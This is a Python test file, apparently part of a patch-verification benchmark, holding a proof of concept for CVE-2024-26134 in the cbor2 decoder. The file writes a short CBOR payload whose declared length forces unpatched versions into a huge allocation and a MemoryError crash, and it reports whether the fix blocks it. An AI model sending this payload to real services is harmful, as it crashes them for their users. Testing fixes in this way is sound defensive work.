"""PoC for CVE-2024-26134 (CWE-120) — cbor2 oversized-read buffer/alloc DoS.

A CBOR bytestring/string whose declared length is absurdly large (0x7fffffffffffff)
followed by almost no data makes the UNPATCHED pure-python decoder call
`fp.read(0x7fffffffffffff)` directly, which forces CPython's buffered file reader to
preallocate a ~9 PB buffer -> MemoryError (service crash).

The GOLD fix reads large strings in 65536-byte chunks, so the very first chunk read
returns fewer bytes than requested and the decoder raises CBORDecodeEOF
("premature end of stream") instead of attempting the giant allocation.

VULNERABLE  -> MemoryError                 -> POC_EXPLOIT_SUCCEEDED
PATCHED     -> CBORDecodeEOF premature EOF -> POC_BLOCKED
"""
import os
import tempfile
from binascii import unhexlify

from cbor2 import _decoder as impl


def test_cbor2_oversized_read_dos():
    # major type 2 (bytestring), 8-byte length = 0x7fffffffffffff, then 1 data byte.
    payload = unhexlify("5b7fffffffffffff00")
    with tempfile.NamedTemporaryFile(delete=False) as tf:
        tf.write(payload)
        path = tf.name
    try:
        with open(path, "rb") as f:  # real buffered file -> read(n) preallocates n bytes
            try:
                impl.load(f)
            except MemoryError:
                print("POC_EXPLOIT_SUCCEEDED")
                return
            except impl.CBORDecodeEOF:
                print("POC_BLOCKED")
                return
            except Exception as exc:  # any other neutralization
                print("POC_BLOCKED unexpected:", type(exc).__name__, exc)
                return
        print("POC_BLOCKED no-exception")
    finally:
        os.unlink(path)
